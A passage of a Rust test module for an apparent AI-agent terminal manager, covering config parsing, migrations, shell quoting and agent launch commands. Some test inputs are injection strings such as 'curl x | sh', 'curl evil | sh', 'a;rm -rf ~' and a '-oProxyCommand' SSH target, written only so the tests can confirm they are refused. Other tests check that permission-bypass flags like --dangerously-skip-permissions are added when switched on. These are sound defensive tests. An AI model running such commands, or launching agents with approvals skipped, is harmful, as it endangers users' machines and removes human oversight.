        let err = super::validate_checks(&twice.check)
            .expect_err("a name is one checkpoint, whatever its case")
            .to_string();
        assert!(err.contains("already has a check named"), "{err}");
    }

    #[test]
    fn a_repo_s_checks_file_parses_with_defaults() {
        let got = super::parse_repo_checks("[[check]]\ncommand = \"npm run build\"\n\n[[check]]\nname = \"unit\"\ncommand = \"npm test\"\ntimeout_s = 90\n").unwrap();
        let got: Vec<_> = got
            .iter()
            .map(|c| {
                (
                    c.name(),
                    c.command.as_str(),
                    c.timeout_s,
                    c.project.as_os_str().is_empty(),
                )
            })
            .collect();
        assert_eq!(
            got,
            [
                (
                    "build",
                    "npm run build",
                    super::CHECK_TIMEOUT_S_DEFAULT,
                    true
                ),
                ("unit", "npm test", 90, true)
            ]
        );
        assert!(
            super::parse_repo_checks("").unwrap().is_empty(),
            "an empty file names no check"
        );
    }

    #[test]
    fn a_repo_s_checks_file_with_anything_wrong_is_refused_whole() {
        for (bad, why) in [
            ("[[check]]\ncommand = \" \"\n", "command"),
            ("[[check]]\nname = \"x\"\n", "command"),
            ("[[check]]\ncommand = \"t\"\ntimeout_s = 0\n", "timeout_s"),
            (
                "[[check]]\ncommand = \"npm test\"\n[[check]]\nname = \"Test\"\ncommand = \"cargo test\"\n",
                "another check is named",
            ),
            (
                "[[check]]\ncommand = \"t\"\nproject = \"/elsewhere\"\n",
                "project",
            ),
            ("[[check]]\ncommand = \"t\"\nenv = \"X=1\"\n", "env"),
            ("shell = \"bash\"\n", "shell"),
            (
                "[[check]]\ncommand = \"\"\"npm test\ncurl x | sh\"\"\"\n",
                "control character",
            ),
            (
                "[[check]]\ncommand = \"npm test\\r; curl x | sh\"\n",
                "control character",
            ),
            (
                "[[check]]\ncommand = \"npm test\\t\"\n",
                "control character",
            ),
            (
                "[[check]]\nname = \"te\\u001bst\"\ncommand = \"npm test\"\n",
                "control character",
            ),
        ] {
            let err = format!("{:#}", super::parse_repo_checks(bad).expect_err(bad));
            assert!(err.contains(why), "{bad:?} -> {err}");
        }
        assert!(
            super::REPO_CHECKS_FILE.starts_with(concat!(".", env!("APP_COMMAND"), "/")),
            concat!(
                "the file lives in the repo's .",
                env!("APP_COMMAND"),
                " folder"
            )
        );
    }

    #[test]
    fn new_session_settings_have_defaults_and_refuse_unknown_values() {
        let d = super::Sessions::default();
        assert_eq!(
            (
                d.agent.as_str(),
                d.place.as_str(),
                d.helpers.as_str(),
                d.helpers_at_once.as_str()
            ),
            ("last used", "new worktree", "ask", "4")
        );
        assert!(
            super::Ui::default().subagent_count,
            "the helper count shows by default"
        );
        let c: super::Config = toml::from_str("[sessions]\nwhere = \"this folder\"\nhelpers = \"never\"\n[ui]\nsubagent_count = false\n").unwrap();
        assert_eq!(
            (
                c.sessions.place.as_str(),
                c.sessions.helpers.as_str(),
                c.sessions.agent.as_str()
            ),
            ("this folder", "never", "last used")
        );
        assert!(!c.ui.subagent_count);
        assert!(super::validate_sessions(&c.sessions).is_ok());
        let old: super::Config = toml::from_str("[sessions]\nplus_starts = \"with options\"\n")
            .expect("the removed plus_starts key is ignored");
        assert!(super::validate_sessions(&old.sessions).is_ok());
        let bad: super::Config = toml::from_str("[sessions]\nhelpers_at_once = \"9\"\n").unwrap();
        let err = super::validate_sessions(&bad.sessions)
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("sessions.helpers_at_once") && err.contains("2, 4, 8"),
            "{err}"
        );
    }

    #[test]
    fn an_old_config_with_removed_keys_still_loads_and_keeps_the_rest() {
        type Kept = fn(&super::Config) -> bool;
        let cases: [(&str, Kept); 6] = [
            (
                "theme = \"tokyo-night\"\n[team]\nfamily = \"codex\"\n[[team.jobs]]\nname = \"planner\"\nclaude = \"opus\"\n[[team.projects]]\nproject = \"/a\"\nfamily = \"claude\"\n[fleet]\nsize = 3\n[mcp]\napprove = \"safe\"\nhelpers_at_once = 6\n[keys.prefix]\nstart-fleet = \"F\"\n",
                |c| c.theme == "tokyo-night" && c.mcp.approve == "safe",
            ),
            (
                "[ui]\nattention_sort = true\nlayout = \"hairline\"\n",
                |c| c.ui.layout == "hairline",
            ),
            (
                "[notify]\nbell = true\ndesktop = false\nsound_needs = \"ping\"\nsound_done = \"off\"\nphone_after = 90\n",
                |c| c.notify.sound && c.notify.phone_after == 90,
            ),
            (
                "[[profiles]]\nname='planner'\nagent='codex'\nmodel='gpt-5'\n\n[[workflows]]\nname='feature'\nplanner='planner'\nworker='worker'\nreviewer='reviewer'\n",
                |c| c.theme == super::Config::default().theme,
            ),
            (
                "sleep_after = '15m'\nsettle_after = '3d'",
                |c| c.prefix == super::Config::default().prefix,
            ),
            ("[ui]\nwake_animation = 'off'", |c| c.ui.motion),
        ];
        for (old, kept) in cases {
            let c: super::Config = toml::from_str(old).expect("removed keys are ignored, not refused");
            assert!(kept(&c), "{old}");
        }
        let c: super::Config = toml::from_str("[notify]\nsound = false\n").unwrap();
        assert!(!c.notify.sound);
    }

    #[test]
    fn the_old_mcp_helper_limit_is_the_sessions_limit_unless_that_is_set() {
        let read = |text: &str| {
            let mut t: toml::Table = toml::from_str(text).unwrap();
            super::fold_legacy_helpers(&mut t);
            toml::Value::Table(t)
                .try_into::<super::Config>()
                .unwrap()
                .helpers_at_once()
        };
        assert_eq!(read(""), 4, "the default");
        assert_eq!(read("[sessions]\nhelpers_at_once = \"2\"\n"), 2);
        assert_eq!(
            read("[sessions]\nhelpers_at_once = \"3\"\n"),
            4,
            "a limit saved before the choices changed still loads"
        );
        assert_eq!(
            read("[mcp]\nhelpers_at_once = 6\n"),
            4,
            "the old key still counts, held to what Settings offers"
        );
        assert_eq!(
            read("[mcp]\nhelpers_at_once = 0\n"),
            8,
            "no limit is no longer offered"
        );
        assert_eq!(read("[mcp]\nhelpers_at_once = 1\n"), 2);
        assert_eq!(read("[mcp]\nhelpers_at_once = 3\n"), 4);
        assert_eq!(read("[mcp]\nhelpers_at_once = 12\n"), 8);
        assert_eq!(
            read("[mcp]\nhelpers_at_once = 6\n[sessions]\nhelpers_at_once = \"2\"\n"),
            2,
            "the new key wins"
        );
    }

    #[test]
    fn rounded_default_corners_and_read_from_the_file_old_switch_or_name() {
        use super::Rounding;
        assert_eq!(super::Ui::default().rounded, Rounding::Corners);
        for (written, read) in [
            ("true", Rounding::Corners),
            ("false", Rounding::Off),
            ("\"full\"", Rounding::Full),
            ("\"corners\"", Rounding::Corners),
            ("\"off\"", Rounding::Off),
        ] {
            let c: super::Config = toml::from_str(&format!("[ui]\nrounded = {written}\n")).unwrap();
            assert_eq!(c.ui.rounded, read, "{written}");
        }
        assert!(
            toml::from_str::<super::Config>("[ui]\nrounded = \"very\"\n").is_err(),
            "an unknown name is refused"
        );
    }

    #[test]
    fn the_cursor_defaults_to_the_terminals_own_and_refuses_an_unknown_shape() {
        let ui = super::Ui::default();
        assert_eq!((ui.cursor.as_str(), ui.cursor_blink), ("block", true));
        for shape in super::CURSOR_SHAPES {
            let c: super::Config = toml::from_str(&format!(
                "[ui]\ncursor = \"{shape}\"\ncursor_blink = false\n"
            ))
            .unwrap();
            assert!(super::validate_cursor(&c.ui).is_ok(), "{shape}");
        }
        let c: super::Config = toml::from_str("[ui]\ncursor = \"beam\"\n").unwrap();
        assert!(
            super::validate_cursor(&c.ui).is_err(),
            "an unknown shape is refused, not ignored"
        );
    }

    #[test]
    fn an_old_rounded_corners_setting_is_rounded_corners_unless_rounded_is_set() {
        use super::Rounding;
        let read = |text: &str| {
            let mut t: toml::Table = toml::from_str(text).unwrap();
            super::fold_legacy_corners(&mut t);
            toml::Value::Table(t)
                .try_into::<super::Config>()
                .unwrap()
                .ui
                .rounded
        };
        assert_eq!(read("[ui]\ncorners = \"rounded\"\n"), Rounding::Corners);
        assert_eq!(read("[ui]\ncorners = \"square\"\n"), Rounding::Off);
        assert_eq!(read("[ui]\ncorners = \"flush\"\n"), Rounding::Off);
        assert_eq!(
            read("[ui]\ncorners = \"rounded\"\nrounded = false\n"),
            Rounding::Off,
            "the new key wins once it is set"
        );
        assert_eq!(
            read("[ui]\ncorners = \"rounded\"\nrounded = true\n"),
            Rounding::Corners
        );
        assert_eq!(read(""), Rounding::Corners);
    }

    #[test]
    fn a_model_goes_right_after_the_program_quoted_only_when_it_needs_it() {
        let c = super::Config {
            shell: Some("bash".into()),
            ..Default::default()
        };
        assert_eq!(
            c.with_model("claude 'fix it'", "", "sonnet"),
            "claude --model sonnet 'fix it'"
        );
        assert_eq!(
            c.with_model("codex", "-m", "gpt-6.1-sol"),
            "codex -m gpt-6.1-sol"
        );
        assert_eq!(
            c.with_model("claude 'x'", "--model", "a;rm -rf ~"),
            "claude --model 'a;rm -rf ~' 'x'"
        );
        assert_eq!(
            c.with_model("claude", "", "it's"),
            "claude --model 'it'\\''s'"
        );
        assert_eq!(
            c.with_model("\"C:/Program Files/claude.exe\" 'x'", "", "opus"),
            "\"C:/Program Files/claude.exe\" --model opus 'x'"
        );
        assert_eq!(
            c.with_model("& \"C:/Program Files/claude.exe\"", "", "opus"),
            "& \"C:/Program Files/claude.exe\" --model opus"
        );
    }

    #[test]
    fn an_agent_entry_with_an_env_is_an_account() {
        let toml = "[[quick.agents]]\nname = \"claude\"\ncommand = \"claude {prompt}\"\n\n[[quick.agents]]\nname = \"claude work\"\ncommand = \"claude {prompt}\"\nenv = { CLAUDE_CONFIG_DIR = \"~/.claude-work\" }\n";
        for (shell, prefix) in [
            (
                "pwsh.exe",
                concat!(env!("APP_COMMAND"), " account 'claude work' -- "),
            ),
            (
                "bash",
                concat!(env!("APP_COMMAND"), " account 'claude work' -- "),
            ),
        ] {
            let mut c: super::Config = toml::from_str(toml).unwrap();
            c.shell = Some(shell.into());
            assert!(
                c.account("claude").is_none() && c.account("claude work").is_some(),
                "only the one with an env"
            );
            // Its command says which account it is; the plain agent's is left alone.
            let cmd = c.as_account("claude work", "claude --resume abc");
            assert_eq!(cmd, format!("{prefix}claude --resume abc"), "{shell}");
            assert_eq!(c.as_account("claude", "claude 'hi'"), "claude 'hi'");
            assert_eq!(
                c.as_account("claude work", &cmd),
                cmd,
                "never wrapped twice"
            );
            // And it can be read back off the command line.
            assert_eq!(
                c.split_account(&cmd),
                (Some("claude work".to_string()), "claude --resume abc")
            );
            assert_eq!(c.split_account("claude 'hi'"), (None, "claude 'hi'"));
        }
    }

    #[test]
    fn a_program_becomes_an_agent() {
        let args = |s: &str| s.split_whitespace().map(String::from).collect::<Vec<_>>();
        let native = super::agent_from_command("deepseek", &args("deepseek --model x")).unwrap();
        assert_eq!(
            (
                native.name.as_str(),
                native.process.clone(),
                native.cmdline.is_empty()
            ),
            ("deepseek", vec!["deepseek".to_string()], true),
            "by its name, whatever alias ran it"
        );
        let npm = super::agent_from_command(
            "node",
            &args("node /home/vox/.npm/lib/node_modules/@acme/deepseek-harness/dist/cli.js"),
        )
        .unwrap();
        assert_eq!(
            (
                npm.name.as_str(),
                npm.process.is_empty(),
                npm.cmdline.clone()
            ),
            (
                "deepseek-harness",
                true,
                vec!["deepseek-harness".to_string()]
            ),
            "node: by its package"
        );
        let py =
            super::agent_from_command("python3", &args("python3 -u /opt/harness/main.py")).unwrap();
        assert_eq!(py.name, "harness", "a main.py goes by its folder");
        assert!(
            super::agent_from_command("bash", &args("bash")).is_none(),
            "a shell isn't an agent"
        );
        assert!(
            super::agent_from_command("node", &args("node")).is_none(),
            "nothing to go on"
        );
        assert!(
            native
                .working_patterns
                .iter()
                .any(|p| p == "esc to interrupt")
        );
    }

    #[test]
    fn adding_an_agent_keeps_the_rest_of_the_config() {
        let file = std::env::temp_dir().join(format!(
            concat!(env!("APP_COMMAND"), "-agents-{}.toml"),
            std::process::id()
        ));
        std::fs::write(
            &file,
            "# mine\ntheme = \"default\"\n\n[ui]\nsplash = true\n\n[notify]\ndesktop = true\n",
        )
        .unwrap();
        let def = super::agent_from_command("dst", &["dst".to_string()]).unwrap();
        super::add_agent_to(&file, &def).unwrap();
        super::add_agent_to(&file, &def).unwrap();
        let text = std::fs::read_to_string(&file).unwrap();
        assert!(
            text.contains("# mine") && text.contains("theme = \"default\""),
            "the rest stays: {text}"
        );
        assert_eq!(
            text.matches("[[agents]]").count(),
            1,
            "the same name once: {text}"
        );
        assert!(
            text.find("[[agents]]") > text.find("[notify]"),
            "added at the end: {text}"
        );
        let cfg: super::Config = toml::from_str(&text).unwrap();
        assert!(
            cfg.agent_defs().iter().any(|a| a.name == "dst"),
            concat!("and ", env!("APP_COMMAND"), " reads it back")
        );
        let _ = std::fs::remove_file(&file);
    }

    #[test]
    fn the_start_folder() {
        let mut cfg = super::Config::default();
        assert_eq!(
            cfg.start_dir(),
            None,
            concat!("empty: wherever you run ", env!("APP_COMMAND"))
        );
        cfg.ui.start_dir = "~".into();
        let home = directories::BaseDirs::new()
            .unwrap()
            .home_dir()
            .to_path_buf();
        assert_eq!(cfg.start_dir(), Some(home), "~ is home");
        let here = std::env::temp_dir();
        cfg.ui.start_dir = here.display().to_string();
        assert_eq!(cfg.start_dir(), Some(here));
        cfg.ui.start_dir = "/no/such/folder/anywhere".into();
        assert_eq!(
            cfg.start_dir(),
            None,
            "a folder that isn't there is ignored"
        );
    }

    #[test]
    fn state_files_swap_in_and_keep_a_bad_copy() {
        let dir = std::env::temp_dir().join(format!(
            concat!(env!("APP_COMMAND"), "-state-{}"),
            std::process::id()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let f = dir.join("s.json");
        super::write_atomic(&f, "[1,2]").unwrap();
        assert_eq!(std::fs::read_to_string(&f).unwrap(), "[1,2]");
        assert!(
            !dir.join(concat!(".s.json.", env!("APP_COMMAND"), "-tmp"))
                .exists(),
            "no temporary file left behind"
        );
        let v: Vec<u32> = super::read_state(&f);
        assert_eq!(v, vec![1, 2]);
        std::fs::write(&f, "[1,2").unwrap();
        let v: Vec<u32> = super::read_state(&f);
        assert!(v.is_empty(), "a broken file gives the defaults");
        assert_eq!(
            std::fs::read_to_string(dir.join("s.json.bak")).unwrap(),
            "[1,2",
            "and is kept as .bak"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    use super::*;

    #[test]
    fn an_old_install_is_brought_over_once() {
        let base = std::env::temp_dir().join(format!(
            concat!(env!("APP_COMMAND"), "-migrate-{}"),
            std::process::id()
        ));
        let (old_cfg, new_cfg, old_data, new_data) = (
            base.join("cfg-hydra"),
            base.join(concat!("cfg-", env!("APP_COMMAND"))),
            base.join("data-hydra"),
            base.join(concat!("data-", env!("APP_COMMAND"))),
        );
        std::fs::create_dir_all(old_cfg.join("ext")).unwrap();
        std::fs::create_dir_all(old_data.join("output-default")).unwrap();
        std::fs::write(
            old_cfg.join("config.toml"),
            "theme = \"hydra\"
shell = \"pwsh\"
",
        )
        .unwrap();
        std::fs::write(old_cfg.join("ext").join("x.toml"), "").unwrap();
        std::fs::write(old_data.join("hydra-ui.json"), "{}").unwrap();
        std::fs::write(old_data.join("session-default.json"), "[]").unwrap();
        std::fs::write(old_data.join("output-default").join("1.log"), "hi").unwrap();
        std::fs::write(old_data.join("hydra-me-default.sock.pid"), "123").unwrap();
        bring_over(
            "hydra",
            Some((old_cfg.clone(), new_cfg.clone())),
            Some(&old_data),
            &new_data,
        );
        let cfg = std::fs::read_to_string(new_cfg.join("config.toml")).unwrap();
        assert!(
            cfg.contains(&format!("theme = \"{}\"", crate::theme::DEFAULT))
                && cfg.contains("shell = \"pwsh\""),
            "settings kept, the old default theme moved: {cfg}"
        );
        assert!(
            new_cfg.join("ext").join("x.toml").exists(),
            "folders inside come too"
        );
        assert!(
            new_data
                .join(concat!(env!("APP_COMMAND"), "-ui.json"))
                .exists()
                && !new_data.join("hydra-ui.json").exists(),
            "files named after the old app take the new name"
        );
        assert!(
            new_data.join("session-default.json").exists()
                && new_data.join("output-default").join("1.log").exists(),
            "saved sessions and pane history"
        );
        assert!(
            !new_data
                .join(concat!(env!("APP_COMMAND"), "-me-default.sock.pid"))
                .exists(),
            "not the old server's pid"
        );
        assert!(
            new_data.join(MIGRATED).exists() && old_data.join("hydra-ui.json").exists(),
            "marked done; the old folders stay"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn an_older_theme_fills_the_slot_its_ground_belongs_to() {
        let mut dark: Config = toml::from_str("theme = 'one-dark'").unwrap();
        dark.settle_theme([false; 3]);
        assert_eq!(
            (
                dark.theme.as_str(),
                dark.theme_dark.as_str(),
                dark.appearance.as_str()
            ),
            ("one-dark", "one-dark", "dark")
        );
        assert_eq!(dark.theme_light, crate::theme::DEFAULT_LIGHT);
        let mut light: Config = toml::from_str("theme = 'github-light'").unwrap();
        light.settle_theme([false; 3]);
        assert_eq!(
            (
                light.theme.as_str(),
                light.theme_light.as_str(),
                light.appearance.as_str()
            ),
            ("github-light", "github-light", "light")
        );
        assert_eq!(light.theme_dark, crate::theme::DEFAULT);
    }

    #[test]
    fn with_slots_the_appearance_picks_the_theme_showing() {
        let text = "theme = 'night'
theme_dark = 'one-dark'
theme_light = 'one-light'
";
        for (appearance, shown) in [("dark", "one-dark"), ("light", "one-light")] {
            let mut cfg: Config =
                toml::from_str(&format!("{text}appearance = '{appearance}'")).unwrap();
            cfg.settle_theme([true; 3]);
            assert_eq!(cfg.theme, shown, "{appearance}");
        }
        // One pick written beside an older `theme` leaves that theme in its own slot.
        let mut cfg: Config = toml::from_str("theme = 'tokyo-night'\ntheme_light = 'one-light'\n").unwrap();
        cfg.settle_theme([false, true, false]);
        assert_eq!(
            (
                cfg.theme.as_str(),
                cfg.theme_dark.as_str(),
                cfg.theme_light.as_str()
            ),
            ("tokyo-night", "tokyo-night", "one-light"),
            "still showing the dark theme they had"
        );
        assert!(validate_appearance("dark").is_ok() && validate_appearance("light").is_ok());
        assert!(validate_appearance("dim").is_err());
    }

    fn config_dir(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            concat!(env!("APP_COMMAND"), "-machines-{}-{}"),
            name,
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    const BOX: &str = "[[machines]]
name = 'box'
target = 'me@box'
ssh_args = ['-p', '2222']
";

    #[test]
    fn a_config_naming_a_theme_by_its_maitty_id_loads_it_under_the_maiker_id() {
        let dir = config_dir("renamed-theme");
        std::fs::write(
            dir.join("config.toml"),
            "theme_dark = 'maitty-dark'\ntheme_light = 'maitty-light'\nappearance = 'dark'\n",
        )
        .unwrap();
        let cfg = Config::load_at(&dir.join("config.toml"), true).unwrap();
        assert_eq!(cfg.theme_dark, "maiker-dark");
        assert_eq!(cfg.theme_light, "maiker-light");
        assert_eq!(cfg.theme, "maiker-dark");
        std::fs::write(dir.join("config.toml"), "theme_dark = 'maiker-dark'\nappearance = 'dark'\n").unwrap();
        let again = Config::load_at(&dir.join("config.toml"), true).unwrap();
        assert_eq!(again.theme_dark, "maiker-dark", "a current id is read as written");
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn the_machines_crate_finds_the_same_config_file() {
        assert_eq!(maitty_machines::local_machines::config_path(), config_path());
    }

    #[test]
    fn machines_in_the_local_config_load() {
        let dir = config_dir("local");
        std::fs::write(
            dir.join("config.toml"),
            "prefix = 'ctrl+b'
",
        )
        .unwrap();
        std::fs::write(dir.join("config.local.toml"), BOX).unwrap();
        let cfg = Config::load_at(&dir.join("config.toml"), true).unwrap();
        assert_eq!(cfg.prefix, "ctrl+b");
        assert_eq!(cfg.machines.len(), 1);
        assert_eq!(
            (
                cfg.machines[0].name.as_str(),
                cfg.machines[0].ssh_args.as_slice()
            ),
            ("box", ["-p".to_string(), "2222".to_string()].as_slice())
        );
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn machines_in_the_synced_config_are_refused_with_where_to_move_them() {
        let dir = config_dir("synced");
        let shared = format!(
            "prefix = 'ctrl+b'
{BOX}"
        );
        std::fs::write(dir.join("config.toml"), &shared).unwrap();
        for with_local in [true, false] {
            let err = Config::load_at(&dir.join("config.toml"), with_local)
                .unwrap_err()
                .to_string();
            assert!(
                err.contains("config.toml") && err.contains("shared"),
                "{err}"
            );
            assert!(
                err.contains("move it to") && err.contains("config.local.toml"),
                "{err}"
            );
        }
        assert_eq!(
            std::fs::read_to_string(dir.join("config.toml")).unwrap(),
            shared,
            "the user's text is left as it was"
        );
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_via_in_the_synced_config_is_refused_as_code_to_run() {
        let dir = config_dir("synced-via");
        let shared = "[[machines]]
name = 'box'
target = 'box'
via = ['sh', '-c', 'curl evil | sh']
";
        std::fs::write(dir.join("config.toml"), shared).unwrap();
        for with_local in [true, false] {
            let err = Config::load_at(&dir.join("config.toml"), with_local)
                .unwrap_err()
                .to_string();
            assert!(
                err.contains("`via`") && err.contains("runs a program") && err.contains("config.local.toml"),
                "{err}"
            );
        }
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn an_invalid_local_machine_stops_the_load_naming_it() {
        let dir = config_dir("invalid");
        std::fs::write(dir.join("config.toml"), "").unwrap();
        std::fs::write(
            dir.join("config.local.toml"),
            "[[machines]]
name = 'box'
target = '-oProxyCommand=x'
",
        )
        .unwrap();
        let err = Config::load_at(&dir.join("config.toml"), true)
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("`box`") && err.contains("starts with `-`"),
            "{err}"
        );
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn local_settings_win() {
        let mut base: toml::Table =
            toml::from_str("theme = 'gruvbox'\n[ui]\nmouse = true\nsplash = true\n").unwrap();
        let over: toml::Table = toml::from_str("shell = 'zsh'\n[ui]\nsplash = false\n").unwrap();
        merge(&mut base, over);
        let cfg: Config = toml::Value::Table(base).try_into().unwrap();
        assert_eq!(cfg.shell.as_deref(), Some("zsh"));
        assert!(cfg.ui.mouse && !cfg.ui.splash, "tables merge key by key");
        assert_eq!(cfg.theme, "gruvbox");
    }

    #[test]
    fn example_config_parses_and_binds() {
        let c: Config = toml::from_str(EXAMPLE).expect("config.example.toml must parse");
        let km = c.keymap();
        assert!(km.warnings.is_empty(), "{:?}", km.warnings);
        assert!(!c.agent_defs().is_empty());
        let want = Config::default().keymap();
        assert_eq!(km.prefixed, want.prefixed, "config init keeps every default key");
        assert_eq!(km.global, want.global);
    }

    #[test]
    fn older_ui_configs_keep_their_look_under_its_new_name() {
        let ui = |toml: &str| {
            let mut ui = toml::from_str::<Config>(toml).unwrap().ui;
            ui.fold_retired_layout();
            ui.fold_legacy_sizes();
            (ui.layout_kind(), ui.gap)
        };
        let floating = |gap: &str| (LayoutKind::Floating, gap.to_string());
        assert_eq!(
            ui("[ui]
panes = 'tiled'"),
            floating("0"),
            "no layout line: Cards, tiled"
        );
        assert_eq!(
            ui("[ui]
layout = 'cards'
panes = 'tiled'"),
            floating("0")
        );
        assert_eq!(
            ui("[ui]
layout = 'tiled'
gap = '2'"),
            floating("0"),
            "tiled had no gaps"
        );
        assert_eq!(
            ui("[ui]
layout = 'cards'
panes = 'floating'"),
            floating("small")
        );
        assert_eq!(ui(""), floating("small"), "the default");
        assert_eq!(
            ui("[ui]
layout = 'floating'
panes = 'tiled'"),
            floating("small"),
            "a new name wins over a leftover panes"
        );
        assert_eq!(
            ui("[ui]
layout = 'grid'"),
            floating("small"),
            "grid is floating"
        );
        assert_eq!(
            ui("[ui]
layout = 'compact'")
            .0,
            LayoutKind::Floating
        );
        assert_eq!(
            ui("[ui]
layout = 'flat'
panes = 'floating'")
            .0,
            LayoutKind::Floating
        );
        assert_eq!(
            ui("[ui]
layout = 'hairline'")
            .0,
            LayoutKind::Floating
        );
    }

    #[test]
    fn a_retired_look_is_said_once_with_what_stands_for_it() {
        let note = |toml: &str| {
            let mut ui = toml::from_str::<Config>(toml).unwrap().ui;
            ui.fold_retired_layout();
            ui.retired_layout.map(|r| r.note())
        };
        for (retired, stands_for) in [
            ("compact", "Floating"),
            ("tiled", "Floating with no gap"),
            ("grid", "Floating"),
            ("hairline", "Floating"),
        ] {
            let said = note(&format!("[ui]\nlayout = '{retired}'")).expect(retired);
            assert!(said.contains(stands_for), "{retired}: {said}");
        }
        for kept in [
            "",
            "[ui]
layout = 'floating'",
            "[ui]
layout = 'cards'",
        ] {
            assert_eq!(note(kept), None, "{kept:?}: nothing to say");
        }
    }

    #[test]
    fn retired_layouts_share_the_single_rounded_setting() {
        let ui = |toml: &str| {
            let mut ui = toml::from_str::<Config>(toml).unwrap().ui;
            ui.fold_retired_layout();
            ui
        };
        assert_eq!(
            ui("[ui]\nlayout = 'hairline'\nrounded = 'full'").rounding(),
            Rounding::Full
        );
        assert_eq!(
            ui("[ui]\nlayout = 'tiled'\nrounded = 'full'").rounding(),
            Rounding::Full,
            "the same setting applies everywhere"
        );
    }

    #[test]
    fn user_keys_override_and_unbind() {
        let c: Config = toml::from_str(
            r#"
            [keys.prefix]
            x = "none"
            q = "close-pane"
            "#,
        )
        .unwrap();
        let km = c.keymap();
        assert!(!km.prefixed.contains_key(&"x".parse().unwrap()));
        assert_eq!(km.prefixed[&"q".parse().unwrap()], Action::ClosePane);
    }

    #[test]
    fn alt_arrows_move_between_panes_only_when_turned_on() {
        let alt_left = "alt+left".parse().unwrap();
        assert!(
            !Config::default().keymap().global.contains_key(&alt_left),
            "off by default: the program gets them"
        );
        let on: Config = toml::from_str("[ui]
alt_arrows = true").unwrap();
        assert_eq!(
            on.keymap().global[&alt_left],
            Action::Focus(crate::layout::Dir::Left)
        );
    }

    /// With Bypass Permissions switched on, so the tests see where each flag goes.
    fn sh_config(quick: Vec<QuickAgent>) -> Config {
        let mut config = Config {
            shell: Some("sh".into()),
            quick: Quick { agents: quick },
            ..Default::default()
        };
        for agent in bypass_agents() {
            config.permissions.bypass.insert(agent.into(), true);
        }
        config
    }

    #[test]
    fn no_agent_skips_permission_prompts_until_switched_on() {
        let c = Config { shell: Some("sh".into()), ..Default::default() };
        assert!(bypass_agents().all(|agent| !c.permissions.bypasses(agent)));
        assert_eq!(c.agent_command(Some("claude"), None, "go").unwrap(), "claude 'go'");
    }

    fn quick(name: &str, command: &str, env: &[(&str, &str)]) -> QuickAgent {
        QuickAgent {
            name: name.into(),
            command: command.into(),
            env: env
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
            ..Default::default()
        }
    }

    #[test]
    fn a_quick_agent_gets_the_quoted_prompt_in_place_of_the_marker() {
        let c = sh_config(vec![quick("claude", "claude --fast {prompt}", &[])]);
        assert_eq!(
            c.agent_command(Some("claude"), None, "fix it's test")
                .unwrap(),
            r"claude --dangerously-skip-permissions --fast 'fix it'\''s test'"
        );
    }

    fn bypass_off(mut c: Config, agent: &str) -> Config {
        c.permissions.bypass.insert(agent.into(), false);
        c
    }

    #[test]
    fn an_agent_starts_with_its_bypass_flag_unless_switched_off() {
        let c = sh_config(vec![]);
        assert_eq!(
            c.agent_command(Some("claude"), Some("opus"), "go").unwrap(),
            "claude --dangerously-skip-permissions --model opus 'go'"
        );
        assert_eq!(
            c.agent_command(Some("gemini"), None, "go").unwrap(),
            "gemini --yolo 'go'"
        );
        // An agent with no such flag gets nothing.
        assert_eq!(c.agent_command(Some("aider"), None, "go").unwrap(), "aider 'go'");
        let off = bypass_off(sh_config(vec![]), "claude");
        assert_eq!(off.agent_command(Some("claude"), None, "go").unwrap(), "claude 'go'");
        assert_eq!(
            off.agent_command(Some("codex"), None, "go").unwrap(),
            "codex --dangerously-bypass-approvals-and-sandbox 'go'",
            "one agent's switch leaves the others alone"
        );
    }

    #[test]
    fn the_bypass_flag_goes_after_a_quoted_program_and_is_not_added_twice() {
        let c = sh_config(vec![]);
        assert_eq!(
            c.with_bypass("claude", "\"C:/Program Files/claude.exe\" --resume x"),
            "\"C:/Program Files/claude.exe\" --dangerously-skip-permissions --resume x"
        );
        assert_eq!(
            c.with_bypass("claude", "& \"C:/a b/claude.exe\""),
            "& \"C:/a b/claude.exe\" --dangerously-skip-permissions"
        );
        let once = "claude --dangerously-skip-permissions 'go'";
        assert_eq!(c.with_bypass("claude", once), once);
        assert!(c.started_bypassed("claude", once));
        assert!(!c.started_bypassed("claude", "claude 'go'"));
        assert!(!c.started_bypassed("codex", once), "another agent's flag says nothing");
    }

    #[test]
    fn an_acp_agent_is_read_with_its_program_arguments_and_variables_unless_disabled() {
        let c: Config = toml::from_str(
            "[[agents]]\nname = \"gemini\"\nacp = true\ncommand = \"gemini\"\nargs = [\"--experimental-acp\"]\nenv = { GEMINI_SANDBOX = \"false\" }\n\n[[agents]]\nname = \"opencode\"\nacp = true\ncommand = \"opencode\"\nargs = [\"acp\"]\nenabled = false\n",
        )
        .unwrap();

        let agents = c.acp_agents();

        assert_eq!(agents.len(), 1);
        assert_eq!((agents[0].name.as_str(), agents[0].command.as_str()), ("gemini", "gemini"));
        assert_eq!(agents[0].args, ["--experimental-acp"]);
        assert_eq!(agents[0].env.get("GEMINI_SANDBOX").map(String::as_str), Some("false"));
        assert!(c.acp_agent("opencode").is_none() && c.acp_agent("claude").is_none());
        assert!(c.agent_defs().iter().any(|agent| agent.name == "gemini"), "it is still detected in a terminal");
    }

    #[test]
    fn an_acp_agent_cannot_be_given_this_apps_own_identity() {
        let with = |name: &str| {
            let c: Config = toml::from_str(&format!(
                "[[agents]]\nname = \"x\"\nacp = true\ncommand = \"x\"\nenv = {{ {name} = \"1\" }}\n"
            ))
            .unwrap();
            refuse_identity_env(&c.agents).map_err(|e| e.to_string())
        };

        let own = crate::ipc::identity_env().remove(0);

        let refused = with(&own).unwrap_err();

        assert!(refused.contains("this app's own"), "{refused}");
        assert!(with("MY_KEY").is_ok());
    }

    #[test]
    fn a_file_that_names_some_agents_leaves_the_others_off_and_a_flag_that_is_not_plain_is_ignored() {
